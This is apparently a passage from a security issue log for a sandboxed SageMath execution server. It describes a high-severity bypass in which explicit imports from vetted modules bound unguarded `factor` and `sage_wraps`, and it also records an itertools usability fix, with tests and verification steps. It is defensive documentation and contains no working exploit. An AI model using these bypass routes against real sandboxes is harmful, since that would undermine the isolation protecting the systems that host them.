An unguarded `factor` passes `dontfactor` to `Expression.factor` inside
Sage, where the boundary does not see it, so the text reached Maxima
unchecked: the route item 129 closed. Sage's own `sage_wraps` takes
`assigned` and copies the attributes it names onto any object: the route
item 124 closed for the namespace's `sage_wraps`. Item 129's test covered
only the star form, and item 124's first review noted that a star export
binds Sage's own `sage_wraps`, relying on the guarded `update_wrapper`
behind it.

Found 2027-01-01 while designing a rule for explicit imports from vetted
modules, by intersecting the shipped lists with the guarded names.

### Why high

It reopened, for three names in three vetted modules, routes that items 129
and 124 (both critical) closed. What stands behind those guards still held:
Maxima runs confined (item 127), so what reached it was Maxima source text
without its process and file functions; and the guarded `update_wrapper`
still refused a module on either side and every merge but `__dict__`, so
Sage's own `sage_wraps` could not copy a module's namespace. Verified by
reading the code and by the inert checks below; no exploit was attempted.

### The fix

- `imports.GUARDED_NAMES` names every guard and shim the worker installs
  in the namespace. A test keeps it equal to them, so a new guard cannot be
  left out.
- `imports.vetted_names` is a module's screened list without those names,
  and every authorization a list grants reads it: the star expansion, the
  explicit import the validator permits, and the dotted chain.
- The rewrite splits an explicit vetted import. The guarded names stay the
  namespace's, an alias binding the namespace's object, and the rest are
  imported as written. So `from sage.modular.dims import factor, CO_delta`
  still works, with the guarded `factor`.
- The dotted spelling of a guarded name is refused like any other reach
  into a module: "name the function directly: 'factor'".

### How to verify

Written first, and failing against the code before the fix:

- `tests/test_security.py::test_a_vetted_import_never_binds_a_name_the_worker_guards`
  checks the star, explicit, aliased and dotted spellings against a list
  naming `factor`, `sage_wraps` and `attrcall`, and that the validator
  refuses a tree that still imports one.
- `test_no_shipped_star_export_binds_a_guarded_name` runs the same checks
  on every guarded name in both shipped lists.
- `tests/test_sage_worker.py::test_the_guarded_names_are_every_guard_the_worker_installs`
  keeps `GUARDED_NAMES` equal to the worker's guards and shims.

On real Sage, the boundary tables gain the explicit imports from
`sage.modular.dims` and `sage.rings.qqbar`, refused with "A variable not to
factor over", `sage_wraps(f, assigned=('__name__',))` after the star and
the explicit import, refused as the namespace's `sage_wraps` refuses it, and
the dotted spellings. The counterweight checks that `factor(12)` and the
module's own mathematics still compute after the explicit import.

### Corpus

Unchanged on SageMath 11.0's doctests, 2027-01-01: the verdict fingerprint
is still 96578a5a.... No doctest spells a guarded name from a vetted
module, and the sweep excludes every example holding an import.

### Status

Fixed 2027-01-01.

## 139. `from itertools import product` could not bind itertools' own function — usability — DONE

### What was wrong

Callers write `from itertools import product` constantly. The server could
not give them itertools' function. The import was dropped as naming an
offered name, which bound SageMath's symbolic `product` and answered
`list(product([1, 2], [3, 4]))` with `[3, 4, 3, 4]`. Since item 137 it is
refused with the Cartesian spelling instead, which is right but still a
refusal of ordinary Python. Every other itertools function
(`permutations`, `combinations`, `chain`, `groupby`, ...) was refused
outright, as `itertools` was on no list.

The same drop applied to the curated SageMath modules: an explicit
`from <vetted module> import a` naming only offered names bound the
namespace's object, not the module's. The star import of the same module
binds the module's.

### The fix

- `itertools` joins `CANDIDATE_MODULES` in `scripts/generate_star_exports.py`.
  It screens clean as a whole on both runtimes, with 20 public names.
  Curation, not the screen, is the decision. Every name is an iterator
  combinator whose documentation gives its pure-Python equivalent. The
  ones that apply a function (`starmap`, `accumulate`, `groupby`,
  `filterfalse`, `takewhile`, `dropwhile`) apply the caller's own, as
  `map`, `filter` and `sorted` already do. They hand values back only
  through iteration and calls, which the boundary guards. The module
  exposes no module object, no file, no process and no string-path
  attribute access. Both star-export artifacts were regenerated; each diff
  is the `itertools` entry and the header text.
- The rewrite keeps an explicit import from a vetted module real, so it
  binds the module's own objects, as the star import does. Two kinds of
  name still bind the namespace's object: the guarded names (item 138),
  and a listed name this runtime's module lacks, when the namespace offers
  it. `from sage.rings.integer import Integer` now runs instead of being
  dropped, and binds the same object.
- A dotted spelling is a star-export spelling only for a module under a
  package the namespace binds. Nothing binds `itertools`, so
  `itertools.product` is refused, as `import itertools` is. Both now say
  how to import the functions.
- The `("itertools", "product")` entry leaves item 137's table.
- `permutations(v, 2)` fails with "Expected int as r": itertools wants a
  Python int, and the preparser reads `2` as SageMath's Integer.
  `combinations`, `islice`, `repeat` and `batched` accept it. The error now
  carries a hint: `permutations(v, int(2))`, or `Permutations(v, 2)`.

### How to verify

Written first, and failing against the code before the fix:

- `tests/test_security.py::test_an_explicit_vetted_import_binds_the_modules_own_object`
  covers plain, aliased and mixed imports, a guarded name beside the rest,
  and a listed name the module lacks, offered or not.
- `test_itertools_imports_by_name_and_not_as_a_module` checks the shipped
  list, the explicit, aliased and star imports, and the refusals of
  `import itertools` and `itertools.product`.
- The structural tests admit `itertools` as the one module outside
  `sage.`.

On real Sage, `test_itertools_functions_import_and_compute` checks:

- `product`, aliased and with `repeat=`, and the star import;
- `permutations` with `int(2)`, and its hint without it;
- `accumulate`, `starmap` over a lambda, `groupby` and `islice`;
- the two refusals;
- that `from sage.rings.integer import Integer` still computes.

`test_every_sage_spelling_hint_computes` runs the new `itertools` spelling.

### Corpus

Unchanged on SageMath 11.0's doctests, 2027-01-01: the verdict fingerprint
is still 96578a5a.... The sweep excludes every example holding an import,
and the doctests that write `itertools.` import it in an earlier example,
which binds the name for the examples after it.

### Status

Fixed 2027-01-01.
